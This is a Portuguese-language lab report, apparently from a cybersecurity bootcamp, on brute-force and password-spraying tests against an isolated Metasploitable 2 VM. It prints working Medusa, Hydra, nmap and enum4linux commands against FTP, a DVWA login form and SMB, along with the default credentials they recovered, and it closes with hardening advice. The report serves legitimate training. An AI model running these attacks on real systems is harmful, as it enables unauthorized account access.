# 🛡️ Simulação de Ataques de Força Bruta com Kali Linux e Medusa

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Nmap](https://img.shields.io/badge/Nmap-000000?style=for-the-badge&logo=target&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-B22222?style=for-the-badge&logo=linux&logoColor=white)
![Hydra](https://img.shields.io/badge/Hydra-8B0000?style=for-the-badge&logo=kalilinux&logoColor=white)

> **Aviso Ético:** Todos os testes documentados neste projeto foram executados exclusivamente em ambiente de laboratório local e isolado, utilizando máquinas virtuais controladas para fins educacionais no **Santander Bootcamp Cibersegurança (DIO)**.

---

## 🎯 Objetivo do Projeto

Demonstrar, na prática, o funcionamento de ataques de força bruta e *password spraying* contra serviços comuns (FTP, Formulário Web e SMB), validar acessos obtidos em ambiente controlado e propor contramedidas defensivas eficazes.

### 🧭 Índice
1. [Arquitetura do Laboratório](#1-arquitetura-do-laboratório)
2. [Reconhecimento e Enumeração (`nmap`)](#2-reconhecimento-e-enumeração-nmap)
3. [Cenários de Testes Controlados (Medusa & Hydra)](#3-cenários-de-testes-controlados-medusa)
4. [Medidas de Mitigação e Hardening](#4-medidas-de-mitigação-e-hardening)
5. [Lições Aprendidas](#5-lições-aprendidas)

### 📁 Estrutura do Projeto
```text
01-brute-force-medusa/
├── README.md        # Relatório técnico completo (Red + Blue Team)
├── images/          # 11 evidências visuais (enumeração, ataques e validações)
└── wordlists/       # Listas reduzidas controladas usadas nos testes
```

---

## 1. Arquitetura do Laboratório

* **Virtualizador:** VirtualBox
* **Modo de Rede:** Host-Only (isolada da internet e da rede externa, garantindo que o alvo vulnerável não fique exposto)
* **Máquina Atacante:** Kali Linux — IP: `192.168.56.101` (`eth0`)
* **Máquina Alvo:** Metasploitable 2 — IP: `192.168.56.102`

### Checklist de Conectividade
- [x] VMs configuradas em rede isolada (`Host-Only`)
- [x] Identificação do IP do atacante (`ip a`) e do alvo
- [x] Validação de conectividade a partir do Kali:
  ```bash
  ping 192.168.56.102
  ```
  * **Resultado:** 26 pacotes transmitidos, 26 recebidos, **0% de perda** (`rtt avg = 4.454 ms`).

![Identificação do IP do Kali Linux](./images/02-kali-ip.jpg)
![Teste de conectividade via ping](./images/01-conectividade-ping.jpg)

---

## 2. Reconhecimento e Enumeração (`nmap`)

Varredura direcionada às portas dos serviços avaliados no escopo do laboratório (`FTP`, `SSH`, `HTTP` e `SMB`) com detecção de versões (`-sV`):

```bash
nmap -p 21,22,80,445,139 -sV 192.168.56.102
```

### Serviços Identificados

| Porta | Estado | Serviço | Versão Detectada |
|-------|--------|---------|------------------|
| `21/tcp` | `open` | `ftp` | `vsftpd 2.3.4` |
| `22/tcp` | `open` | `ssh` | `OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)` |
| `80/tcp` | `open` | `http` | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` |
| `139/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |
| `445/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |

![Varredura de portas e serviços com nmap](./images/03-nmap-enumeracao.jpg)

---

## 3. Cenários de Testes Controlados (Medusa)

### 3.1 Ataque de Força Bruta em FTP
* **Wordlists utilizadas:**
  * [`wordlists/users.txt`](./wordlists/users.txt) (`user`, `msfadmin`, `admin`, `root`)
  * [`wordlists/pass.txt`](./wordlists/pass.txt) (`123456`, `password`, `qwerty`, `msfadmin`)
* **Comando executado:**
  ```bash
  medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
  ```
  * `-h`: endereço IP do alvo
  * `-U`: arquivo com a lista de usuários
  * `-P`: arquivo com a lista de senhas
  * `-M ftp`: módulo do serviço FTP (porta 21)
  * `-t 6`: número de *threads* simultâneas para acelerar os testes
* **Resultado obtido:**
  * `ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]`
* **Validação manual do acesso:**
  * Conexão validada via cliente `ftp 192.168.56.102` com `msfadmin:msfadmin`, retornando `230 Login successful.` e acesso ao prompt `ftp>`.

![Execução do Medusa contra o serviço FTP](./images/04-medusa-ftp.jpg)
![Validação de acesso manual no FTP](./images/05-validacao-ftp.png)

### 3.2 Automação em Formulário Web (DVWA)
* **Alvo e inspeção da requisição:**
  * Página de login do DVWA: `http://192.168.56.102/dvwa/login.php`
  * Via aba *Network* do navegador, identificou-se requisição `POST` enviando os campos `username`, `password` e `Login=Login`, com resposta `302` redirecionando para `login.php` contendo `"Login failed"` em tentativas inválidas.
* **Adaptação de ferramenta (Medusa → Hydra):**
  * Nos testes iniciais com o Medusa (`-M web-form`), o módulo retornou `error code 302`, pois espera resposta `200 OK` e não trata nativamente o redirecionamento `302` do `login.php`.
  * Seguindo a flexibilidade do laboratório, o ataque foi adaptado para o **Hydra** (`http-post-form`), incluindo todos os campos reais do formulário (incluindo `&Login=Login`) para evitar falsos positivos.
* **Comando executado:**
  ```bash
  hydra 192.168.56.102 http-post-form -L users.txt -P pass.txt -t 6 '/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed'
  ```
* **Resultado obtido:**
  * `[80][http-post-form] host: 192.168.56.102   login: admin   password: password`
  * `1 of 1 target successfully completed, 1 valid password found` (em 16 tentativas, sem falsos positivos).
* **Validação manual do acesso:**
  * Acesso confirmado via navegador em `http://192.168.56.102/dvwa/index.php` com `admin:password` (`You have logged in as 'admin'`).

![Inspeção da requisição POST no DVWA](./images/06-dvwa-network-inspecao.png)
![Execução do Hydra contra o formulário do DVWA](./images/07-hydra-dvwa.png)
![Validação de acesso autenticado no DVWA](./images/08-validacao-dvwa.png)

### 3.3 Password Spraying e Enumeração em SMB
* **Enumeração de usuários (`enum4linux`):**
  ```bash
  enum4linux -a 192.168.56.102 | tee enum4_output.txt
  ```
  * A partir dos usuários identificados na análise, foi montada a lista [`wordlists/smb_users.txt`](./wordlists/smb_users.txt) (`user`, `msfadmin`, `service`), combinada com poucas senhas comuns em [`wordlists/senhas_spray.txt`](./wordlists/senhas_spray.txt) (`password`, `123456`, `Welcome123`, `msfadmin`).
* **Comando executado (`smbnt`):**
  ```bash
  medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
  ```
* **Resultado obtido:**
  * `ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`
* **Validação manual do acesso:**
  ```bash
  smbclient -L //192.168.56.102 -U msfadmin
  ```
  * Autenticação confirmada em `WORKGROUP\msfadmin` (`Samba 3.0.20-Debian`), listando os compartilhamentos `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e `msfadmin` (*Home Directories*), além de indicar suporte legado a **SMB1**.

![Enumeração SMB com enum4linux](./images/09-enum4linux-smb.png)
![Password Spraying em SMB com Medusa](./images/10-medusa-smb.jpg)
![Validação de compartilhamentos SMB com smbclient](./images/11-validacao-smbclient.png)

---

## 4. Medidas de Mitigação e Hardening

### FTP (Porta `21`)
* **Política de senhas fortes e conscientização:** eliminar credenciais padrão (`msfadmin:msfadmin`) e treinar usuários contra senhas previsíveis.
* **Redução da superfície de ataque:** manter o serviço FTP desabilitado ou restrito via firewall, expondo-o apenas quando estritamente necessário e para IPs autorizados.
* **Monitoramento de credenciais vazadas:** verificar ativamente se contas corporativas apareceram em vazamentos (*leaks*) e forçar rotação imediata.
* **Bloqueio de tentativas (*Rate Limiting* / Fail2Ban):** limitar falhas consecutivas por IP para neutralizar ferramentas automatizadas com múltiplas *threads* (como o Medusa).
* **Migração para protocolo seguro:** substituir o FTP tradicional (que trafega credenciais em texto claro) por **SFTP** (sobre SSH) ou **FTPS** (sobre TLS).

### Formulário Web — DVWA
* **Limitação de tentativas (*Rate Limiting* / *Account Lockout*):** bloquear ou aplicar atraso progressivo após poucas falhas consecutivas por IP ou usuário.
* **Proteção contra automação (*Tokens* anti-CSRF e CAPTCHA):** como os nomes dos parâmetros HTML sempre ficam visíveis para o navegador (evitando depender apenas de "segurança por obscuridade"), exigir um *token* dinâmico por requisição ou CAPTCHA quebra ferramentas estáticas como Medusa/Hydra.
* **Autenticação Multifator (MFA) e HTTPS:** impedir acesso mesmo em caso de senha comprometida e criptografar as credenciais em trânsito (evitando HTTP em texto claro).

### SMB (Portas `139` / `445`)
* **Política de senhas complexas e exclusivas:** eliminar senhas previsíveis ou iguais ao nome do usuário (`msfadmin:msfadmin`) que viabilizam ataques de *password spraying*.
* **Princípio do Menor Privilégio:** restringir permissões de contas comuns e limitar quem pode acessar compartilhamentos administrativos como `ADMIN$`, reduzindo o impacto caso uma conta seja comprometida.
* **Bloqueio de enumeração anônima (*Null Sessions*):** desativar listagem anônima de usuários e compartilhamentos (mitigando a coleta inicial feita pelo `enum4linux`).
* **Desativação do SMBv1 e atualização do Samba:** migrar para **SMBv2/v3** com assinatura habilitada (*SMB Signing*) e restringir as portas `139`/`445` via firewall apenas à rede interna autorizada.

---

## 5. Lições Aprendidas

* **Aprendizado prático como motor da curiosidade:** colocar a mão na massa em laboratório controlado abriu espaço para investigar além do roteiro básico — explorando manuais (`nmap`, `medusa`, `hydra`, `smbclient`) e entendendo o porquê de cada parâmetro.
* **Versatilidade do Kali Linux e adaptação de ferramentas:** quando o módulo `web-form` do Medusa esbarrou no código HTTP `302` do DVWA, foi possível diagnosticar o comportamento via *DevTools (Network)*, identificar falsos positivos e adaptar o ataque para o **Hydra** (`http-post-form`) com os campos exatos do formulário.
* **Ciclo completo (Red + Blue Team):** nenhum teste termina na saída da ferramenta; validar manualmente o acesso obtido (`ftp`, navegador, `smbclient`) e propor contramedidas reais (menor privilégio, bloqueio de enumeração anônima, tokens anti-CSRF, limitação de tentativas e eliminação de protocolos legados) consolidou a visão completa do papel de analista de cibersegurança.
